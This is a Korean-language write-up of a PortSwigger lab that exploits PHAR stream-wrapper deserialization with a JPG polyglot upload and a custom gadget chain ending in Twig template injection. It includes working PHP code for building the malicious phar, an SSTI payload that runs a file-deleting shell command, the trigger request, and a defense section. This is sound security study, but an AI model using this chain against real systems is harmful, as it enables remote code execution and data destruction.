# Lab: Using PHAR deserialization to deploy a custom gadget chain

## 개요

- **난이도**: Practitioner
- **주제**: Insecure Deserialization — PHAR 스트림 래퍼 역직렬화 / PHAR-JPG 폴리글롯 / 커스텀 가젯 체인 + Twig SSTI
- **링크**: https://portswigger.net/web-security/deserialization/exploiting/lab-deserialization-using-phar-deserialization-to-deploy-a-custom-gadget-chain

## 목표

앱이 `unserialize()` 를 직접 호출하지 않아도, **`phar://` 스트림 래퍼**를 이용해 역직렬화를 유발하고
커스텀 가젯 체인 + Twig SSTI 로 RCE 를 수행하여 `carlos` 홈 디렉터리의 `morale.txt` 를 삭제한다.

- 계정: `wiener:peter`
- 아바타 업로드 기능은 JPG 만 허용한다.

## 배경 개념 — `phar://` 스트림 래퍼 취약점 (쉬운 정리)

### 1. PHAR란?

```
[PHAR = PHP Archive]
  여러 PHP 파일을 하나로 묶은 아카이브 (Java 의 JAR, 일반 tar 에 대응).
  구조:
    ┌─────────────────────────────────────────────┐
    │ Stub        : 실행 진입점. 반드시             │
    │               "__HALT_COMPILER();" 를 포함    │
    ├─────────────────────────────────────────────┤
    │ Manifest    : 파일 목록 + ★메타데이터★        │
    │               메타데이터는 "직렬화된 PHP 객체" │
    ├─────────────────────────────────────────────┤
    │ File contents : 실제 파일 데이터들            │
    ├─────────────────────────────────────────────┤
    │ Signature   : 무결성 서명(선택, .phar 기본)   │
    └─────────────────────────────────────────────┘
```

### 2. 왜 취약한가 — "자동 역직렬화"

```
[핵심]
  PHP 가 phar 파일을 열 때(phar://), Manifest 의 메타데이터를 "자동으로 unserialize" 한다.
  개발자가 unserialize() 를 코드에 쓰지 않아도,
  "파일 관련 함수에 phar:// 경로를 넘기는 것" 만으로 역직렬화가 트리거된다.

[트리거되는 대표 함수들]
  file_exists(), filesize(), file_get_contents(), file_put_contents(),
  is_file(), is_dir(), is_readable(), getimagesize(), exif_imagetype(),
  md5_file(), sha1_file(), copy(), stat(), fopen(), ...
```

```
[비유]
  "파일인지 확인만 하는 함수" 에 phar:// 경로를 주면,
  그 함수가 내부적으로 phar 를 열어보면서
  안에 들어있던 (악성) 객체를 복원해 버린다.
  → side-effect 없는 조회 함수가 역직렬화 sink 가 된다.
```

### 3. 성립 조건

```
  1) 공격자가 phar 파일(폴리글롯)을 서버에 올릴 수 있어야 함
     - 여기서는 "아바타 업로드" 기능
  2) 공격자가 파일 함수에 넘길 경로(phar://...)를 제어할 수 있어야 함
     - 여기서는 avatar 파라미터 (GET /cgi-bin/avatar.php?avatar=...)
  3) PHP 버전이 취약해야 함
     - PHP 8.0 이상에서는 대부분의 파일 연산에서 phar 메타데이터 자동
       역직렬화가 완화되어, 이 기법은 주로 PHP 7.x 이하에서 성립한다.
  4) phar 로 인식되려면 파일 안에 "__HALT_COMPILER();" 마커가 필요
```

### 4. 업로드 검증을 어떻게 통과하는가 → 폴리글롯

```
  업로드는 JPG 만 허용 → 순수 .phar 는 거부됨.
  그래서 "JPG 로도 유효하고, PHAR 로도 유효한" 파일 = 폴리글롯을 만든다.
  (아래 "폴리글롯 파일 생성" 참고)
```

## 취약 지점

```
[근본 원인]
  1) 사용자 제어 경로를 파일 함수에 그대로 전달
     - avatar 파라미터 값이 그대로 file_exists() 등에 들어감
     - phar:// 스킴을 필터링하지 않음 → phar 역직렬화 트리거
  2) phar 메타데이터가 신뢰되어 임의 객체로 복원됨
  3) 커스텀 가젯 체인(CustomTemplate/Blog)과 Twig 템플릿 엔진이 결합
```

```
[소스코드 분석(개념)]
  /cgi-bin/ 인덱스에서 Blog.php, CustomTemplate.php 참조 확인
  → .php~ (백업) 로 소스 확보
  → CustomTemplate 는 template_file_path 를 파일로 다루며 파일 함수 호출(__destruct 계열)
  → Blog->desc 가 Twig 템플릿으로 렌더링되는 흐름
  → 즉, 직렬화 객체 그래프로 "Twig 에 악성 템플릿" 을 전달할 수 있음
```

## 공격 단계

### 1단계 — 업로드/로드 기능 파악

아바타를 업로드하면 `GET /cgi-bin/avatar.php?avatar=wiener` 로 로드됨을 확인한다.
(업로드 파일은 확장자 없이 사용자명으로 저장됨)

### 2단계 — 소스코드 확보

`/cgi-bin/` 를 요청하면 인덱스에 `Blog.php`, `CustomTemplate.php` 가 보인다.
`.php~` 백업 확장자로 소스를 읽는다.

```
GET /cgi-bin/ HTTP/1.1
GET /cgi-bin/Blog.php~ HTTP/1.1
GET /cgi-bin/CustomTemplate.php~ HTTP/1.1
```

### 3단계 — 가젯 체인 + SSTI 파악

소스에서 `CustomTemplate->template_file_path` 와 `Blog->desc` 를 잇는 체인을 확인하고,
Twig 템플릿 엔진의 SSTI 페이로드를 준비한다.

```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}
```

### 4단계 — 악성 객체 구성

```php
<?php
class CustomTemplate {}
class Blog {}

$object = new CustomTemplate;
$blog = new Blog;
$blog->desc = '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}';
$blog->user = 'user';
$object->template_file_path = $blog;   // CustomTemplate -> Blog(desc=SSTI)
```

### 5단계 — PHAR 파일 생성 (메타데이터에 객체 삽입)

```php
<?php
// 실행 전 php.ini 에서 phar.readonly=0 필요 (phar 생성 시)
$p = new Phar('/tmp/exploit.phar');
$p->startBuffering();
$p->addFromString('test.txt', 'text');
$p->setStub('<?php __HALT_COMPILER(); ?>');  // phar stub 필수
$p->setMetadata($object);                    // ★ 메타데이터 = 위 악성 객체(직렬화됨)
$p->stopBuffering();
```

### 6단계 — PHAR-JPG 폴리글롯 생성

생성한 phar 를 유효한 JPEG 로 위장한다(폴리글롯). 온라인 "phar jpg polyglot" 스크립트를
사용하거나 PortSwigger 제공 파일(`php/phar-jpg-polyglot.jpg`)을 활용한다.

### 7단계 — 업로드 및 phar:// 트리거

폴리글롯을 아바타로 업로드한 뒤, avatar 파라미터를 `phar://` 스트림으로 바꿔 요청한다.

```
GET /cgi-bin/avatar.php?avatar=phar://wiener HTTP/1.1
```

```
[실행 흐름]
  avatar.php 가 phar://wiener 를 파일 함수(file_exists 등)로 처리
    → phar 매니페스트 파싱
    → 메타데이터(CustomTemplate) unserialize
    → 가젯 체인(CustomTemplate → Blog) 동작
    → Blog->desc 가 Twig 로 렌더링 → SSTI
    → exec("rm /home/carlos/morale.txt")  ★ RCE
```

## 폴리글롯 파일 생성 기법

> 폴리글롯(Polyglot) = **동시에 두 개 이상의 파일 포맷으로 유효한 파일**.
> 여기서는 "JPG 로 유효(업로드 검증 통과) + PHAR 로 유효(역직렬화 트리거)" 를 동시에 만족해야 한다.

### 1. 왜 필요한가

```
[업로드 검증 우회]
  - 확장자 검사(.jpg) / MIME 검사(image/jpeg)
  - 내용 검사 → getimagesize(), exif_imagetype()
  순수 phar 는 위 검사를 통과하지 못함
  → 이미지 매직바이트로 시작하면서 내부에 phar 구조를 숨긴다.
```

### 2. PHAR-JPG 폴리글롯 원리

```
[PHP 가 phar 를 인식하는 방법]
  파일 내에서 "__HALT_COMPILER();" 마커를 찾아, 그 뒤의 매니페스트를 읽는다.

[JPEG 가 임의 바이트를 담을 수 있는 영역]
  - COM(comment) 세그먼트 : 마커 FF FE + 길이 + 임의 바이트
  - APPn 세그먼트(EXIF 등)
  → 여기에 phar 의 "__HALT_COMPILER();" + 매니페스트를 삽입

[결과]
  - 파일 앞부분은 JPEG 매직(FF D8 FF ...) → getimagesize 통과
  - PHP 는 내부의 __HALT_COMPILER(); 를 찾아 매니페스트 파싱 → phar 로 동작
```

### 3. 폴리글롯 계열 (일반화)

```
  GIF 폴리글롯   : "GIF89a" 로 시작 + phar 텍스트 stub
  JPG 폴리글롯   : JPEG 매직 + 주석/APP 세그먼트에 phar 삽입   ← 이 랩
  PNG 폴리글롯   : PNG 매직 + tEXt/iTXt 청크 등에 phar 삽입
  BMP/기타       : 매직 + 여유 바이트 영역 활용
  ZIP 폴리글롯   : phar 와 zip 구조를 공유하는 특성 이용
```

### 4. 생성 절차 (정리)

```
  1) 악성 메타데이터를 담은 phar 생성 (Phar::setMetadata)
  2) phar 바이트에서 "__HALT_COMPILER();" + 매니페스트(: 앞의 stub 제외) 추출
  3) 유효한 이미지(JPEG)의 임의 바이트 영역(주석/APP)에 삽입
     - 온라인 "phar jpg polyglot" 스크립트 또는 직접 작성
  4) getimagesize()/exif_imagetype() 로 이미지 검증,
     동시에 PHP phar 로 로드되는지 확인
```

### 5. 주의점

```
  - phar 생성에는 php.ini phar.readonly=0 필요 (읽기는 무관)
  - 매니페스트의 파일 오프셋은 매니페스트 위치 기준 → 폴리글롯 제작 스크립트가 보정
  - 서버가 업로드 이미지를 재인코딩(strip metadata)하면 폴리글롯이 무력화됨
    (이것이 방어책이기도 함)
```

## 방어

```
[근본 원칙]
  사용자 입력으로 스트림 래퍼(phar:// 등)를 선택하지 못하게 한다.
  신뢰할 수 없는 입력을 역직렬화하는 경로를 만들지 않는다.

[구체적 방어]
  1. 경로/스킴 검증
     - 파일 함수에 넘기기 전에 경로를 정규화하고 화이트리스트 검증.
     - "phar://", "php://", "data:", "expect://" 등 위험 스킴 차단.
     - 사용자 입력을 파일명으로 직접 쓰지 않는다 (ID 로 매핑).

  2. 업로드 처리 강화
     - 업로드 이미지를 서버에서 재인코딩(리사이즈/재저장) → 메타데이터·폴리글롯 제거.
     - 확장자·MIME·매직바이트 검증 + 저장 경로/파일명을 서버가 결정.

  3. 역직렬화 회피/제한
     - 신뢰 불가 입력은 unserialize 하지 않는다.
     - 불가피하면 allowed_classes 화이트리스트 + 무결성 서명.
     - phar 메타데이터에 객체를 넣지 않도록 설계(setMetadata 최소화).

  4. 런타임/플랫폼
     - 가능하면 PHP 8.0+ 로 상향(phar 자동 역직렬화 완화).
     - open_basedir 등으로 파일 접근 범위 제한, 불필요 래퍼 비활성.

  5. 템플릿/의존성
     - Twig 최신 유지, 신뢰할 수 없는 입력을 템플릿 소스로 사용하지 않는다.
     - 가젯 후보 클래스/라이브러리 최소화, 미사용 의존성 제거.

  6. 최소 권한/격리
     - 웹 프로세스 권한 최소화, 컨테이너/샌드박스 격리.
```

## 핵심 정리

- 앱은 `unserialize()` 를 직접 쓰지 않았지만, 아바타 파라미터를 `phar://wiener` 로 넘겨 **phar 스트림 래퍼의 자동 역직렬화**를 트리거했다.
- 업로드 검증(JPG)을 통과하기 위해 **PHAR-JPG 폴리글롯**(이미지로도, phar 로도 유효)을 만들어 업로드했다.
- phar 메타데이터로 `CustomTemplate → Blog(desc=SSTI)` 객체를 심어, 역직렬화 → Twig SSTI → `exec("rm /home/carlos/morale.txt")` 로 이어지는 커스텀 가젯 체인을 완성했다.
- 핵심은 "파일 조회 함수가 phar 를 열면 메타데이터를 자동 역직렬화한다" 는 점이며, PHP 8.0+ 에서는 완화된다.

## 배운 점

- `phar://` 는 **unserialize 호출 없이도** 파일 함수를 통해 역직렬화를 유발하는 별도의 공격 표면이다.
- 파일 업로드 검증은 폴리글롯으로 우회될 수 있으므로, 서버에서 **재인코딩**해 메타데이터를 제거하는 것이 실효적 방어다.
- PHAR 구조(Stub/Manifest/Contents/Signature)와 "__HALT_COMPILER();" 마커를 이해하면 폴리글롯 원리가 보인다.
- 가젯 체인은 앱 전용 클래스(CustomTemplate/Blog)와 템플릿 엔진(Twig SSTI)을 연결해 RCE 로 확장될 수 있다.
- 방어의 핵심: 위험 스킴 차단 + 업로드 재인코딩 + 역직렬화 회피/화이트리스트 + PHP 상향 + 최소 권한.
